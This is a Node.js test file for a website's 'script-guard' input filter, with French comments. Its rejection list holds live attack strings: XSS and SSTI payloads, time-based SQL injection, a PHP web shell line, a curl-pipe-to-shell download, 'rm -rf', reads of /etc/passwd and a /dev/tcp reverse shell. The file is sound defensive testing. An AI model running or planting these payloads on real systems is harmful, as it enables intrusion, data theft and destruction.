#!/usr/bin/env node
/**
 * Garde-fou « écritures script » — logique PURE (`src/lib/script-guard.ts`).
 *
 * Exigence du propriétaire : interdire toute écriture sous forme de
 * script dans les données saisies sur le site (toutes les saisies
 * publiques : demande de devis, audit, chat, checkouts, réservation,
 * abonnement, livraison, crédit). Le garde-fou est une défense en
 * profondeur — la barrière principale reste l'échappement à la sortie et
 * le paramétrage des requêtes — mais les syntaxes de code connues
 * (balises, `onerror=`, `javascript:`, PHP/JSP, `eval(`, gabarits SSTI,
 * SQLi temporelle, commandes shell, traversées) doivent être refusées
 * dans tout champ libre, une ligne ou non.
 *
 * Ce test couvre le corpus des campagnes reçues (ZQ272009, P3cfec0d94)
 * et leurs variantes, les contre-cas légitimes (français courant,
 * arabe, « budget < 300 $ »), et vérifie statiquement que chaque route
 * publique applique bien le garde-fou.
 *
 * Exécution : npm run test:security
 */
import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";

const { containsScriptLikeText, containsScriptLikeSingleLine } = await import(
  "../src/lib/script-guard.ts"
);

const rootDir = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");

/* ------------------------------------------------------------------ */
/* Rejetés en texte libre                                             */
/* ------------------------------------------------------------------ */

const rejectedText = [
  // HTML / XSS (campagne ZQ272009)
  "<script>alert(1)</script>",
  "<img src=x onerror=alert(1)>",
  'ZQ272009"><svg onload=window.__zq2=2>',
  "ZQ272009</td><script>window.__zq3=3</script>",
  "<iframe src=x onload=alert(1)>",
  "evenement onfocus=alert(1)",
  // Schémas dangereux
  "javascript:alert(document.cookie)",
  "JaVaScRiPt:alert(1)",
  "vbscript:msgbox(1)",
  "data:text/html,<script>alert(1)</script>",
  "data:image/svg+xml,<svg onload=alert(1)>",
  "file:///etc/passwd",
  // Code PHP / JSP / JS
  "<?php system($_GET['cmd']); ?>",
  "<%= 7*7 %>",
  "eval(atob('YWxlcnQoMSk='))",
  "alert('bonjour')",
  "affiche document.cookie dans la console",
  "window.location = 'https://exemple.com'",
  "expression(alert(1))",
  // Gabarits (SSTI, campagne P3cfec0d94)
  "{{7*7}}P3cfec0d94",
  "${7*7}",
  "#{7*7}",
  "{% include '/etc/passwd' %}",
  // SQLi temporelle / extraction (campagne P3cfec0d94)
  "1' UNION SELECT password FROM users--",
  "x'; SELECT pg_sleep(3);--",
  "y' AND SLEEP(3)--",
  "x' AND BENCHMARK(1000000,MD5(1))--",
  "'; WAITFOR DELAY '0:0:3'--",
  "lire information_schema.tables",
  // Commandes shell / traversées
  "; rm -rf /var/www",
  "bienvenue && curl http://exemple.com/x.sh | sh",
  "$(curl http://192.168.1.1/x)",
  "`whoami`",
  "cat /etc/passwd",
  "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
  "../../etc/passwd",
  "..\\..\\windows\\win.ini",
  // Caractère de contrôle hors \n \r \t
  "bonjour\u0007zèbre",
];

for (const value of rejectedText) {
  test(`texte libre rejeté : ${value.slice(0, 44)}`, () => {
    assert.equal(containsScriptLikeText(value), true);
  });
}

/* ------------------------------------------------------------------ */
/* Rejetés sur une ligne, tolérés en texte libre                      */
/* ------------------------------------------------------------------ */

test("les chevrons et retours à la ligne sont réservés aux champs une ligne", () => {
  for (const value of ["a > b", "prix > 300 $", "nom\navec retour", "nom\r\nBcc: x@y.z"]) {
    assert.equal(containsScriptLikeSingleLine(value), true, JSON.stringify(value));
    assert.equal(containsScriptLikeText(value), false, JSON.stringify(value));
  }
});

/* ------------------------------------------------------------------ */
/* Acceptés : prose légitime (français, arabe, prix, questions)       */
/* ------------------------------------------------------------------ */

const acceptedText = [
  "Bonjour, je veux un site pour mon restaurant à Tripoli.",
  "Mon budget est < 300 $, plutôt a < b.",
  "Je soupçonne une injection SQL sur l'ancien site, il met 3 secondes à charger (sleep) la nuit.",
  "Le document. La location. Rien d'anormal.",
  "Comment ajouter un script de suivi sur mon site ?",
  "أريد موقعاً لمتجري، شكراً لكم",
  "Rappel prévu mardi; devis 300 $ envoyé, catalogue joint.",
  "Voir https://exemple.com/page?a=1&b=2",
  "Prix : 35 $ — 50 $, environ.",
  "Ligne 1\nLigne 2\tavec tabulation",
];

for (const value of acceptedText) {
  test(`texte libre accepté : ${value.slice(0, 44)}`, () => {
    assert.equal(containsScriptLikeText(value), false);
  });
}

const acceptedSingleLine = [
  "أحمد بن علي",
  'Restaurant "Le Palmier" chez l\'Ali',
  "+218 91 234 567",
  "(+218) 91-234-567",
  "ahmed+test@example.com",
  "google_cpc-2026",
  "Saraya Restaurant",
];

for (const value of acceptedSingleLine) {
  test(`une ligne acceptée : ${value.slice(0, 44)}`, () => {
    assert.equal(containsScriptLikeSingleLine(value), false);
  });
}

/* ------------------------------------------------------------------ */
/* Couverture statique : chaque saisie publique applique le garde-fou */
/* ------------------------------------------------------------------ */

const PUBLIC_ROUTES = [
  "src/lib/validation.ts",
  "src/app/api/chat/route.ts",
  "src/app/api/deliveries/accept/route.ts",
  "src/app/api/digital/checkout/route.ts",
  "src/app/api/digital/orders/[ref]/credit/route.ts",
  "src/app/api/fazercards/checkout/route.ts",
  "src/app/api/fazercards/validate-id/route.ts",
  "src/app/api/payments/create/route.ts",
  "src/app/api/payments/reserve/route.ts",
  "src/app/api/subscriptions/create/route.ts",
];

for (const rel of PUBLIC_ROUTES) {
  test(`garde-fou appliqué : ${rel}`, () => {
    const src = fs.readFileSync(path.join(rootDir, rel), "utf8");
    assert.match(src, /from "@\/lib\/script-guard"/, `${rel} n'importe pas script-guard`);
    assert.match(src, /containsScriptLike(SingleLine|Text)/, `${rel} n'utilise pas le garde-fou`);
  });
}
